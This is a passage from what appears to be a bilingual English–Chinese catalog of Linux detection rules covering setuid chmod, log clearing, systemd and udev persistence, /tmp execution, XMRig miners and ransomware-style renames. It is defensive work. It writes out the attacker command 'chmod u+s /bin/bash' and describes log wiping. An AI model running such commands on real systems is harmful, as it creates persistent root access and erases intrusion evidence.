| ATT&CK | T1548.001 |

### 页面原文

Detects chmod setting the setuid or setgid bit, a standard privilege-escalation persistence step after initial access (for example chmod u+s /bin/bash to keep a root-capable shell).

### 说明

检测 `chmod` 设置 setuid 或 setgid 位。这是初始访问之后标准的提权持久化步骤，例如 `chmod u+s /bin/bash`，留下一个能够变成 root 的 shell。

### 使用场景

- 场景：制造一个带 SUID/SGID 的二进制，为后续提权或持久化做准备。
- 命中条件：`chmod` 设置 setuid 或 setgid。
- 关系：这是「经 SUID 以 root 跑起来的 shell」那条的创建侧。

## 26. System Log Clearing (journal and /var/log)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1070.002 |

### 页面原文

Detects clearing of system logs - vacuuming the systemd journal, or removing / truncating / shredding files under /var/log. A standard step in cryptominer and botnet installs to erase evidence of the intrusion.

### 说明

检测清除系统日志：对 systemd journal 做 vacuum，或删除、截断、粉碎 `/var/log` 下的文件。挖矿程序和僵尸网络安装里，这是抹掉入侵痕迹的标准步骤。

### 使用场景

- 场景：挖矿或僵尸网络安装后清日志。
- 命中条件：journal vacuum，或对 `/var/log` 做删除、截断、粉碎。
- 原文没有写排除 logrotate。

## 27. Systemd Unit Persistence

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1543.002 |

### 页面原文

Detects creation of a systemd service, timer or socket unit in a system or per-user unit directory, a durable persistence mechanism. Noisy on hosts where packages are installed/updated, so intended for the Advanced tier with tuning.

### 说明

检测在系统单元目录或每用户单元目录里创建 systemd 的 service、timer 或 socket 单元。这是能留住的持久化。经常安装或更新软件包的主机会很吵，所以打算放在 Advanced 层并做调优。

### 使用场景

- 场景：用 systemd 服务、定时器或 socket 做持久化。
- 命中条件：在系统或用户单元目录创建这三类单元文件。
- 噪声：装包、升级会写单元。原文定为 Advanced。

## 28. udev Rules Persistence

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1547 |

### 页面原文

Detects creation or modification of a udev rules file, a persistence mechanism that can run an attacker binary on device events. udev is the notable gap in Linux persistence coverage (cron, systemd, ld.so.preload, ssh keys and shell profiles are already covered) and is actively used by recent Linux malware such as sedexp.

### 说明

检测创建或修改 udev 规则文件。这种持久化可以在设备事件发生时运行攻击者的二进制。udev 是 Linux 持久化覆盖里明显还空着的一块：cron、systemd、`ld.so.preload`、SSH 密钥和 shell profile 已经有规则。近期 Linux 恶意软件如 sedexp 在实际使用它。

### 使用场景

- 场景：写 udev 规则，在设备事件时启动攻击者二进制。
- 命中条件：udev 规则文件被创建或修改。
- 原文点名的样本家族是 sedexp。

## 29. Execution from World-Writable / Temporary Directory (Hunting)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Low（低） |
| 平台 | Linux |
| ATT&CK | T1059.004 |

### 页面原文

Hunting signal for a process executing from a world-writable or temporary location (/tmp, /var/tmp, /dev/shm). Common for dropped payloads and in-memory staging, but build tooling, CI jobs, installers and container entrypoints routinely run from these paths too, so it is a lead for triage and not a standing alert. It makes no claim about masquerading: the path says where the binary ran from, not what it pretends to be.

### 说明

从全局可写或临时位置执行进程的狩猎信号，路径包括 `/tmp`、`/var/tmp`、`/dev/shm`。丢下来的载荷和内存中的落地阶段常从这里跑，但构建工具、CI、安装器和容器入口也经常这样，所以它是分诊线索，不是常驻告警。它对「伪装」不做任何声称：路径只说明二进制从哪跑起来，不说明它假装成谁。

### 使用场景

- 场景：狩猎从临时目录执行的载荷。不应当作常驻告警。
- 命中条件：进程映像位于 `/tmp`、`/var/tmp` 或 `/dev/shm`。
- 噪声：构建、CI、安装器、容器入口都会命中。
- 不覆盖：不表示进程在伪装成别的名字。

## 30. XMRig Coinminer

| 项 | 内容 |
|----|------|
| 引擎 | YARA |
| 级别 | Low（低） |
| 平台 | Linux |
| ATT&CK | T1496 |

### 页面原文

Detects the presence of an XMRig-style cryptominer (Linux ELF binaries) from at least two independent marker classes (identity, pool protocol, algorithm, public pool). A match shows miner software is on disk; it does not prove unauthorized or malicious use, so triage against approved mining before escalating.

### 说明

从至少两类互相独立的标记检测 XMRig 风格挖矿程序（Linux ELF）。标记类包括身份、矿池协议、算法、公共矿池。命中说明磁盘上有矿工程序，不说明这次使用未经授权或是恶意的。升级处置之前，先对照已经批准的挖矿做分诊。

### 使用场景

- 场景：磁盘上出现 XMRig 一类矿工程序。
- 命中条件：YARA 至少命中两类标记。
- 不覆盖：不证明正在挖，也不证明未授权。批准的矿工要先排除。

## 31. File Renamed to Ransomware-Style Extension (Linux)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Informational（信息） |
| 平台 | Linux |
| ATT&CK | T1486 |

### 页面原文

Base rule for the mass-rename correlation: a file renamed so that it ends in an extension typical of ransomware (.locked, .encrypted, .crypted, .crypt, .enc, .ransom, .lockbit, .wncry or a variant embedding one of those words). One match is ordinary (a user can name a file anything), so this rule is informational on its own; the correlation "Mass File Rename to Ransomware-Style Extension (Linux)" is the detection. Both load together.

### 说明

这是批量重命名关联的基规则：文件被重命名，新名字以勒索软件典型扩展名结尾。扩展名包括 `.locked`、`.encrypted`、`.crypted`、`.crypt`、`.enc`、`.ransom`、`.lockbit`、`.wncry`，或把这些词嵌进去的变体。一次命中是普通的，用户可以随便起文件名，所以这条规则自己只是 informational。真正的检测是关联规则「Mass File Rename to Ransomware-Style Extension (Linux)」。两条要一起加载。

### 使用场景

- 场景：给批量勒索软件改名规则提供单次事件。不要单独当告警。
- 命中条件：一次重命名的目标扩展名落在上述名单。
- 依赖：和 High 的批量关联规则一起加载。
